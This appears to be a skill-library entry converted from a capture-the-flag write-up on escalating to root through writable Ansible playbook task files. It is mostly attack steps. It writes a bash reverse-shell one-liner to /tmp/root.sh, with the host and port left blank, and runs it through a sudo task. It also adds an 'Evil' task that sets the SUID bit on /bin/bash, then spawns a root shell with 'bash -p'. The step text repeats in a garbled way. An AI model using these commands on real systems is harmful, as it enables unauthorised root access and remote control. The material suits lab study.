---
id: challenge-ansible-playbook-privilege-escalation-9581ef
name: ansible playbook privilege escalation
description: First off, check the content of playbook in /opt/ansible/playbooks. For instance, a file named “httpd.yaml”. Next, check the content of configure files in /opt/ansible/roles/geerlingguy.apache/tasks. And add the exploitable file in this. For example, a file named “shell.yml”. Create a exploit for reverse shell. Then open a listener in local machine. At the end, execute “ansible”
category: pwn
triggers: [ansible playbook privilege escalation, general, unknown, ansible, playbook, privilege, escalation]
tools: [netcat, file]
artifacts: [.yaml, .yml]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-0f54e6e4466a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ansible playbook privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-0f54e6e4466a.json` (`TECH-B39533CB7764CF5E`)
**Source validation:** `imported`

## When to use

- ansible playbook privilege escalation
- general
- Unknown

## Steps

### 1. PrivEsc with Tasks

First off, check the content of playbook in /opt/ansible/playbooks. For instance, a file named “httpd.yaml”. Next, check the content of configure files in /opt/ansible/roles/geerlingguy.apache/tasks. And add the exploitable file in this. For example, a file named “shell.yml”. Create a exploit for reverse shell. Then open a listener in local machine. At the end, execute “ansible” Documented artifact: - name: Install and configure Apache ... roles: - role: geerlingguy.apache tasks: - name: configure firewall firewalld: ...

### 2. PrivEsc with Tasks (command 2)

First off, check the content of playbook in /opt/ansible/playbooks. For instance, a file named “httpd.yaml”. Next, check the content of configure files in /opt/ansible/roles/geerlingguy.apache/tasks. And add the exploitable file in this. For example, a file named “shell.yml”. Create a exploit for reverse shell. Then open a listener in local machine. At the end, execute “ansible” Documented artifact: - hosts: localhost tasks: - name: RShell command: sudo bash /tmp/root.sh

### 3. PrivEsc with Tasks (command 3)

First off, check the content of playbook in /opt/ansible/playbooks. For instance, a file named “httpd.yaml”. Next, check the content of configure files in /opt/ansible/roles/geerlingguy.apache/tasks. And add the exploitable file in this. For example, a file named “shell.yml”. Create a exploit for reverse shell. Then open a listener in local machine. At the end, execute “ansible”

```bash
echo '/bin/bash -i >& /dev/tcp// 0>&1' > /tmp/root.sh
```

### 4. PrivEsc with Automation Task

If the target system runs automation tasks with Ansible Playbook as root and we have write permission of task files (tasks/), we can inject arbitrary commands in yaml file. For example, create a new file /opt/ansible/tasks/evil.yaml. After a while, we can escalate the root privilege by executing the following command. Documented artifact: - hosts: localhost tasks: - name: Evil ansible.builtin.shell: | chmod +s /bin/bash become: true

### 5. PrivEsc with Automation Task (command 2)

If the target system runs automation tasks with Ansible Playbook as root and we have write permission of task files (tasks/), we can inject arbitrary commands in yaml file. For example, create a new file /opt/ansible/tasks/evil.yaml. After a while, we can escalate the root privilege by executing the following command.

```bash
/bin/bash -p
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
